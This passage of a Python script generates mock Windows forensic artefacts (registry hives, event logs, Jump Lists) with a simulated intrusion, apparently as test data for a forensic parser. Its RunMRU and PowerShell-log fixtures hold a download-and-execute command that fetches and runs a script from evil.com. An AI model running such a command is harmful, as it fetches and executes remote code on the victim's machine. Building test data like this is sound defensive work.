        {'path': r'\??\C:\Windows\System32\lsass.exe', 'last_modified': t1, 'size': 98000}
    ]
    shimcache_blob = create_mock_shimcache_blob(shim_entries)
    sys_hive_path = os.path.join(sys_dir, "SYSTEM")
    create_mock_system_hive(sys_hive_path, shimcache_blob)
    print(f"[+] Created mock SYSTEM registry hive: {sys_hive_path}")

    # 4. Create Mock Amcache Hive
    am_apps = [
        {
            'key_name': 'cmd.exe', 'name': 'cmd.exe', 'path': r'C:\Windows\System32\cmd.exe',
            'publisher': 'Microsoft Corporation', 'size': 280000, 'file_id': '00009A8B7C6D5E4F3G2H1I0J9A8B7C6D5E4F3G2H',
            'link_date': int(t1.timestamp())
        },
        {
            'key_name': 'malicious_payload.exe', 'name': 'malicious_payload.exe', 'path': r'C:\Users\ForensicAnalyst\AppData\Local\Temp\malicious_payload.exe',
            'publisher': '', 'size': 54000, 'file_id': '00004F3G2H1I0J9A8B7C6D5E4F3G2H1I0J9A8B7C',
            'link_date': int(t2.timestamp())
        }
    ]
    am_hive_path = os.path.join(am_dir, "Amcache.hve")
    create_mock_amcache_hive(am_hive_path, am_apps)
    print(f"[+] Created mock Amcache Registry hive: {am_hive_path}")

    # 5. Create Mock NTUSER.DAT Hive (RunMRU, TypedPaths, Shellbags)
    commands = ["notepad.exe", "powershell.exe -nop -bypass -c IEX(New-Object Net.WebClient).DownloadString('http://evil.com/p')"]
    typed_paths = [r"C:\Users\ForensicAnalyst\AppData\Local\Temp", r"C:\Windows\System32"]
    shell_folders = [r"C:", r"Users", r"ForensicAnalyst", r"Downloads"]
    ntuser_path = os.path.join(user_dir, "NTUSER.DAT")
    create_mock_ntuser_hive(ntuser_path, commands, typed_paths, shell_folders)
    print(f"[+] Created mock NTUSER.DAT registry hive: {ntuser_path}")

    # 6. Create Mock EVTX Event Logs (Security.evtx, System.evtx, PowerShell.evtx)
    mock_events = [
        {'event_id': 4624, 'timestamp': t1, 'computer': 'FORENSIC-HOST', 'user': 'ForensicAnalyst'}, # Logon
        {'event_id': 4688, 'timestamp': t2, 'computer': 'FORENSIC-HOST', 'user': 'ForensicAnalyst'}, # Process spawn
        {'event_id': 4104, 'timestamp': t2, 'computer': 'FORENSIC-HOST', 'user': 'ForensicAnalyst', 'script': "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload')"}, # PowerShell suspicious script
        {'event_id': 1102, 'timestamp': t3, 'computer': 'FORENSIC-HOST', 'user': 'ForensicAnalyst'} # Log cleared
    ]
    evtx_path = os.path.join(logs_dir, "Security.evtx")
    create_mock_evtx(evtx_path, mock_events)
    print(f"[+] Created mock EVTX Security Log: {evtx_path}")

    # 7. Create OLECF AutomaticDestinations Jump List (Including DestList stream!)
    auto_dest_path = os.path.join(auto_dest_dir, "f01b2c3d4e5f6a7b.automaticDestinations-ms")
    os.makedirs(os.path.dirname(auto_dest_path), exist_ok=True)
    
    # DestList entries
    entries = [
        {'path': r'C:\Windows\System32\cmd.exe', 'last_mod': t3, 'access_count': 15},
        {'path': r'C:\Users\ForensicAnalyst\AppData\Local\Temp\malicious_payload.exe', 'last_mod': t2, 'access_count': 8}
    ]
    destlist_stream = create_mock_destlist_stream(entries)
    
    # Mock OLECF layout
    lnk_data1 = b''
    lnk_data2 = b''
    tmp_lnk1 = lnk_path + ".tmp1"
    tmp_lnk2 = lnk_path + ".tmp2"
    create_mock_lnk(tmp_lnk1, r"C:\Windows\System32\cmd.exe", t1, t2, t3, 280000)
    create_mock_lnk(tmp_lnk2, r"C:\Users\ForensicAnalyst\AppData\Local\Temp\malicious_payload.exe", t1, t2, t3, 54000)
    with open(tmp_lnk1, 'rb') as f1, open(tmp_lnk2, 'rb') as f2:
        lnk_data1 = f1.read()
        lnk_data2 = f2.read()
    os.remove(tmp_lnk1)
    os.remove(tmp_lnk2)

    # Let's pack OLECF structure containing streams: "1", "2", "DestList"
    # To keep it simple and match our OLECF parser:
    # We will serialize three streams in a minimal OLECF container
    # Since our OLECFParser extracts streams based on sector Shift and FAT sector indices,
    # let's write a quick OLECF compiler!
    # A complete OLECF container has sector size 512.
    # Sector 0: Sector containing Directory Entry 0 (Root), Entry 1 ("1"), Entry 2 ("2"), Entry 3 ("DestList")
    # Directory entries are 128 bytes each.
    # Root entry: start sector = 1 (this contains the Mini Stream, which we can ignore if size < 4096 is not used, or we can use regular streams).
    # Since LNK files are usually small (1-4 sectors), we can store them in regular streams starting at sectors:
    # Sector 2: LNK stream "1"
    # Sector 10: LNK stream "2"
    # Sector 20: DestList stream
    # Let's pack OLECF sectors:
    # Sector Size: 512.
    header = bytearray(512)
    struct.pack_into('<8s16sHHHHH6sIIIIIIIII', header, 0, b'\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1', b'\x00'*16, 0x003e, 0x0003, 0xfffe, 9, 6, b'\x00'*6, 0, 1, 1, 0, 4096, 0, 0, 0xfffffffe, 0)
    # Header FAT array starts at offset 76: FAT sector 0 is at offset 76.
    # Let's specify that FAT sector is sector 0!
    struct.pack_into('<I', header, 76, 0)

    # Compile sectors:
    sectors = [bytearray(512) for _ in range(30)]
    # FAT sector (sector 0):
    # Sector 1 (Directory sector) -> chain continues: 0xFFFFFFFE
    # Sector 2 (LNK 1) -> 3 -> 4 -> 5 -> 0xFFFFFFFE
    # Sector 6 (LNK 2) -> 7 -> 8 -> 9 -> 0xFFFFFFFE
    # Sector 10 (DestList) -> 11 -> 12 -> 0xFFFFFFFE
    fat = [0xFFFFFFFE] * 128
    fat[1] = 0xFFFFFFFE
    fat[2] = 3; fat[3] = 4; fat[4] = 5; fat[5] = 0xFFFFFFFE
    fat[6] = 7; fat[7] = 8; fat[8] = 9; fat[9] = 0xFFFFFFFE
    fat[10] = 11; fat[11] = 12; fat[12] = 0xFFFFFFFE
    
    struct.pack_into(f'<{len(fat)}I', sectors[0], 0, *fat)

    # Directory sector (sector 1):
    # Root Entry:
    root_name = "Root Entry".encode('utf-16-le') + b'\x00\x00'
    root_entry = struct.pack('<64sHBBIII16sIQQIQ', root_name, len(root_name), 5, 1, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, b'\x00'*16, 0, 0, 0, 0xFFFFFFFE, 0)
    # Stream "1" Entry:
    s1_name = "1".encode('utf-16-le') + b'\x00\x00'
    s1_entry = struct.pack('<64sHBBIII16sIQQIQ', s1_name, len(s1_name), 2, 1, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, b'\x00'*16, 0, 0, 0, 2, len(lnk_data1))
    # Stream "2" Entry:
    s2_name = "2".encode('utf-16-le') + b'\x00\x00'
    s2_entry = struct.pack('<64sHBBIII16sIQQIQ', s2_name, len(s2_name), 2, 1, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, b'\x00'*16, 0, 0, 0, 6, len(lnk_data2))
    # Stream "DestList" Entry:
    dl_name = "DestList".encode('utf-16-le') + b'\x00\x00'
    dl_entry = struct.pack('<64sHBBIII16sIQQIQ', dl_name, len(dl_name), 2, 1, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, b'\x00'*16, 0, 0, 0, 10, len(destlist_stream))

    sectors[1][0:128] = root_entry
    sectors[1][128:256] = s1_entry
    sectors[1][256:384] = s2_entry
    sectors[1][384:512] = dl_entry

    # Ingest Stream 1 sectors (sectors 2-5)
    lnk1_padded = lnk_data1 + b'\x00' * (2048 - len(lnk_data1))
    sectors[2][:] = lnk1_padded[0:512]
    sectors[3][:] = lnk1_padded[512:1024]
    sectors[4][:] = lnk1_padded[1024:1536]
    sectors[5][:] = lnk1_padded[1536:2048]

    # Ingest Stream 2 sectors (sectors 6-9)
    lnk2_padded = lnk_data2 + b'\x00' * (2048 - len(lnk_data2))
    sectors[6][:] = lnk2_padded[0:512]
    sectors[7][:] = lnk2_padded[512:1024]
    sectors[8][:] = lnk2_padded[1024:1536]
    sectors[9][:] = lnk2_padded[1536:2048]

    # Ingest DestList stream (sectors 10-12)
    dl_padded = destlist_stream + b'\x00' * (1536 - len(destlist_stream))
    sectors[10][:] = dl_padded[0:512]
    sectors[11][:] = dl_padded[512:1024]
    sectors[12][:] = dl_padded[1024:1536]

    # Write Jump List OLECF container
    with open(auto_dest_path, 'wb') as f:
        f.write(header)
        for s in sectors:
            f.write(s)
            
    print(f"[+] Created mock AutomaticDestinations Jump List: {auto_dest_path}")

    # 8. Create CustomDestinations sequential LNK files
    cd_path = os.path.join(custom_dest_dir, "7b8c9d0e1f2a3b4c.customDestinations-ms")
    os.makedirs(os.path.dirname(cd_path), exist_ok=True)
    lnk_data1 = b''
    lnk_data2 = b''
    tmp_lnk1 = lnk_path + ".tmp1"
    tmp_lnk2 = lnk_path + ".tmp2"
    create_mock_lnk(tmp_lnk1, r"C:\Windows\explorer.exe", t1, t2, t3, 4500000)
    create_mock_lnk(tmp_lnk2, r"C:\Windows\System32\notepad.exe", t2, t2, t3, 120000)
    with open(tmp_lnk1, 'rb') as f1, open(tmp_lnk2, 'rb') as f2:
        lnk_data1 = f1.read()
        lnk_data2 = f2.read()
    os.remove(tmp_lnk1)
    os.remove(tmp_lnk2)
    with open(cd_path, 'wb') as f:
        f.write(b'\x01\x00\x00\x00Category1\x00')
        f.write(lnk_data1)
        f.write(b'\x02\x00\x00\x00Category2\x00')
        f.write(lnk_data2)
    print(f"[+] Created mock CustomDestinations Jump List: {cd_path}")
    print("[+] Mock file generation complete.")

if __name__ == "__main__":
    main()
